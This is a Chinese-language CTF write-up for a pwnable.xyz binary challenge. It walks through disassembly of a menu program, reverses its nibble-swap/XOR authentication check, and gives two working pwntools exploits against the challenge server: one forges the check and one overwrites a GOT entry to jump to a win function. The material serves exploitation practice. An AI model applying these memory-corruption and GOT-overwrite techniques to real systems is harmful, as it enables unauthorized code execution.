

![Pasted image 20261104095404.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261104095404.png>)

![Pasted image 20261104095423.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261104095423.png>)

程序只开了canary，一开始想到的是泄露canary然后栈溢出，可是通过程序源码发现似乎不太现实

![Pasted image 20261104095459.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261104095459.png>)

但是程序有后门函数，具体看看这个能进入后门函数的判断逻辑：

![Pasted image 20261104095522.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261104095522.png>)

可以发现是一串二进制操作的移位校验

```data
.rodata:0000000000401D28 ; const char s2
.rodata:0000000000401D28 s2              db 11h                  ; DATA XREF: auth+A4↑o
.rodata:0000000000401D29                 db 0DEh
.rodata:0000000000401D2A                 db 0CFh
.rodata:0000000000401D2B                 db  10h
.rodata:0000000000401D2C                 db 0DFh
.rodata:0000000000401D2D                 db  75h ; u
.rodata:0000000000401D2E                 db 0BBh
.rodata:0000000000401D2F                 db 0A5h
.rodata:0000000000401D30                 db  43h ; C
.rodata:0000000000401D31                 db  1Eh
.rodata:0000000000401D32                 db  9Dh
.rodata:0000000000401D33                 db 0C2h
.rodata:0000000000401D34                 db 0E3h
.rodata:0000000000401D35                 db 0BFh
.rodata:0000000000401D36                 db 0F5h
.rodata:0000000000401D37                 db 0D6h
.rodata:0000000000401D38                 db  96h
.rodata:0000000000401D39                 db  7Fh ; 
.rodata:0000000000401D3A                 db 0BEh
.rodata:0000000000401D3B                 db 0B0h
.rodata:0000000000401D3C                 db 0BFh
.rodata:0000000000401D3D                 db 0B7h
.rodata:0000000000401D3E                 db  96h
.rodata:0000000000401D3F                 db  1Dh
.rodata:0000000000401D40                 db 0A8h
.rodata:0000000000401D41                 db 0BBh
.rodata:0000000000401D42                 db  0Ah
.rodata:0000000000401D43                 db 0D9h
.rodata:0000000000401D44                 db 0BFh
.rodata:0000000000401D45                 db 0C9h
.rodata:0000000000401D46                 db  0Dh
.rodata:0000000000401D47                 db 0FFh
.rodata:0000000000401D48                 db    0
```

```c
.text:0000000000400B04
.text:0000000000400B04 ; =============== S U B R O U T I N E =======================================
.text:0000000000400B04
.text:0000000000400B04 ; Attributes: noreturn bp-based frame
.text:0000000000400B04
.text:0000000000400B04 ; int __fastcall main(int argc, const char **argv, const char **envp)
.text:0000000000400B04                 public main
.text:0000000000400B04 main            proc near               ; DATA XREF: _start+1D↑o
.text:0000000000400B04                                         ; auth+74↑o
.text:0000000000400B04
.text:0000000000400B04 var_44          = dword ptr -44h
.text:0000000000400B04 s               = byte ptr -40h
.text:0000000000400B04 var_10          = qword ptr -10h
.text:0000000000400B04 var_8           = qword ptr -8
.text:0000000000400B04
.text:0000000000400B04 ; __unwind {
.text:0000000000400B04                 push    rbp
.text:0000000000400B05                 mov     rbp, rsp
.text:0000000000400B08                 sub     rsp, 50h
.text:0000000000400B0C                 mov     rax, fs:28h
.text:0000000000400B15                 mov     [rbp+var_8], rax
.text:0000000000400B19                 xor     eax, eax
.text:0000000000400B1B                 call    setup
.text:0000000000400B20                 lea     rax, [rbp+s]
.text:0000000000400B24                 mov     edx, 38h ; '8'  ; n
.text:0000000000400B29                 mov     esi, 0          ; c
.text:0000000000400B2E                 mov     rdi, rax        ; s
.text:0000000000400B31                 call    _memset
.text:0000000000400B36
.text:0000000000400B36 loc_400B36:                             ; CODE XREF: main:loc_400C1B↓j
.text:0000000000400B36                 call    print_menu
.text:0000000000400B3B                 call    read_int32
.text:0000000000400B40                 mov     [rbp+var_44], eax
.text:0000000000400B43                 mov     eax, [rbp+var_44]
.text:0000000000400B46                 cmp     eax, 2
.text:0000000000400B49                 jz      short loc_400B9B
.text:0000000000400B4B                 cmp     eax, 2
.text:0000000000400B4E                 jg      short loc_400B5A
.text:0000000000400B50                 cmp     eax, 1
.text:0000000000400B53                 jz      short loc_400B6D
.text:0000000000400B55                 jmp     loc_400C0C
.text:0000000000400B5A ; ---------------------------------------------------------------------------
.text:0000000000400B5A
.text:0000000000400B5A loc_400B5A:                             ; CODE XREF: main+4A↑j
.text:0000000000400B5A                 cmp     eax, 3
.text:0000000000400B5D                 jz      short loc_400BCA
.text:0000000000400B5F                 cmp     eax, 4
.text:0000000000400B62                 jz      loc_400BF5
.text:0000000000400B68                 jmp     loc_400C0C
.text:0000000000400B6D ; ---------------------------------------------------------------------------
.text:0000000000400B6D
.text:0000000000400B6D loc_400B6D:                             ; CODE XREF: main+4F↑j
.text:0000000000400B6D                 lea     rdi, aName      ; "name: "
.text:0000000000400B74                 mov     eax, 0
.text:0000000000400B79                 call    _printf
.text:0000000000400B7E                 lea     rax, [rbp+s]
.text:0000000000400B82                 mov     rsi, rax
.text:0000000000400B85                 lea     rdi, a32s       ; "%32s"
.text:0000000000400B8C                 mov     eax, 0
.text:0000000000400B91                 call    ___isoc99_scanf
.text:0000000000400B96                 jmp     loc_400C1B
.text:0000000000400B9B ; ---------------------------------------------------------------------------
.text:0000000000400B9B
.text:0000000000400B9B loc_400B9B:                             ; CODE XREF: main+45↑j
.text:0000000000400B9B                 lea     rdi, aNationality ; "nationality: "
.text:0000000000400BA2                 mov     eax, 0
.text:0000000000400BA7                 call    _printf
.text:0000000000400BAC                 lea     rax, [rbp+s]
.text:0000000000400BB0                 add     rax, 20h ; ' '
.text:0000000000400BB4                 mov     rsi, rax
.text:0000000000400BB7                 lea     rdi, a24s       ; "%24s"
.text:0000000000400BBE                 mov     eax, 0
.text:0000000000400BC3                 call    ___isoc99_scanf
.text:0000000000400BC8                 jmp     short loc_400C1B
.text:0000000000400BCA ; ---------------------------------------------------------------------------
.text:0000000000400BCA
.text:0000000000400BCA loc_400BCA:                             ; CODE XREF: main+59↑j
.text:0000000000400BCA                 lea     rdi, aAge       ; "age: "
.text:0000000000400BD1                 mov     eax, 0
.text:0000000000400BD6                 call    _printf
.text:0000000000400BDB                 mov     rax, [rbp+var_10]
.text:0000000000400BDF                 mov     rsi, rax
.text:0000000000400BE2                 lea     rdi, aD         ; "%d"
.text:0000000000400BE9                 mov     eax, 0
.text:0000000000400BEE                 call    ___isoc99_scanf
.text:0000000000400BF3                 jmp     short loc_400C1B
.text:0000000000400BF5 ; ---------------------------------------------------------------------------
.text:0000000000400BF5
.text:0000000000400BF5 loc_400BF5:                             ; CODE XREF: main+5E↑j
.text:0000000000400BF5                 lea     rax, [rbp+s]
.text:0000000000400BF9                 mov     rdi, rax
.text:0000000000400BFC                 call    auth
.text:0000000000400C01                 test    al, al
.text:0000000000400C03                 jz      short loc_400C1A
.text:0000000000400C05                 call    win
.text:0000000000400C0A                 jmp     short loc_400C1A
.text:0000000000400C0C ; ---------------------------------------------------------------------------
.text:0000000000400C0C
.text:0000000000400C0C loc_400C0C:                             ; CODE XREF: main+51↑j
.text:0000000000400C0C                                         ; main+64↑j
.text:0000000000400C0C                 lea     rdi, s          ; "Invalid"
.text:0000000000400C13                 call    _puts
.text:0000000000400C18                 jmp     short loc_400C1B
.text:0000000000400C1A ; ---------------------------------------------------------------------------
.text:0000000000400C1A
.text:0000000000400C1A loc_400C1A:                             ; CODE XREF: main+FF↑j
.text:0000000000400C1A                                         ; main+106↑j
.text:0000000000400C1A                 nop
.text:0000000000400C1B
.text:0000000000400C1B loc_400C1B:                             ; CODE XREF: main+92↑j
.text:0000000000400C1B                                         ; main+C4↑j ...
.text:0000000000400C1B                 jmp     loc_400B36
.text:0000000000400C1B ; } // starts at 400B04
.text:0000000000400C1B main            endp
```


`s1[i] = ((*(_BYTE *)(a1 + i) >> 4) | (16 * *(_BYTE *)(a1 + i))) ^ *((_BYTE *)main + i);`

`((b >> 4) | (16 * b))`：

- `b >> 4`：高 4 位降到低 4 位；
    
- `16 * b` = `b << 4`：低 4 位升到高 4 位；
    
- `|` 合并 → **半字节交换（swap nibbles）**，记作 `swap(b)`。
    

`^ *((_BYTE *)main + i)`：与 `main` 机器码第 `i` 字节异或，记 `m[i]`。

所以每个字节独立：

`s1[i] = swap(name[i]) ^ m[i]`     (i = 0..31)

要 `s1 == s2`，即：

`swap(name[i]) ^ m[i] = s2[i]`

异或可逆，两边 `^ m[i]`：

`swap(name[i]) = s2[i] ^ m[i]`

`swap` 是对合运算（做两次还原），两边再 `swap`：

`name[i] = swap( s2[i] ^ m[i] )`

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./pwn')
e = ELF('./pwn')
p=remote('svc.pwnable.xyz',30031)

# s2 的 32 字节
s2 = bytes([
    0x11, 0xDE, 0xCF, 0x10, 0xDF, 0x75, 0xBB, 0xA5,
    0x43, 0x1E, 0x9D, 0xC2, 0xE3, 0xBF, 0xF5, 0xD6,
    0x96, 0x7F, 0xBE, 0xB0, 0xBF, 0xB7, 0x96, 0x1D,
    0xA8, 0xBB, 0x0A, 0xD9, 0xBF, 0xC9, 0x0D, 0xFF,
])

# main 前 32 字节机器码
main_code = e.read(e.symbols['main'], 32)
log.info(f"main_code = {main_code.hex()}")

# 反推 name
name = bytearray()
for i in range(32):
    x = s2[i] ^ main_code[i]
    name.append(((x >> 4) | ((x << 4) & 0xFF)) & 0xFF)
payload = bytes(name)
log.info(f"payload = {payload}")
log.info(f"payload hex = {payload.hex()}")

# 检查是否有 scanf 会截断的字节
bad = [hex(c) for c in payload if c in b'\x00\x09\x0a\x0b\x0c\x0d\x20']
if bad:
    log.warning(f"含截断字节: {bad}")

p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil(b'name: ')
p.sendline(payload)

# 回菜单后选 4 触发 auth
p.recvuntil(b'> ')
p.sendline(b'4')

p.interactive()
```



# 其他思路

## [fadec0d3](https://pwnable.xyz/user/366/)

>[!TIP]
>这个是任意地址写，程序的逻辑漏洞

```python
from pwn import *

#r = process('challenge')
r = remote('svc.pwnable.xyz', 30031)

strncmp = 0x603018
win = 0x40099c

def main():
  payload = 'A' * 16 + p64(strncmp)

  r.recvuntil('> ')
  r.sendline('2')
  r.recvuntil('nationality: ')
  r.sendline(payload)
  r.recvuntil('> ')
  r.sendline('3')
  r.recvuntil('age: ')
  r.sendline(str(win))
  r.sendline('4')
  r.interactive()

if __name__ == "__main__":
  main()
  
# 
```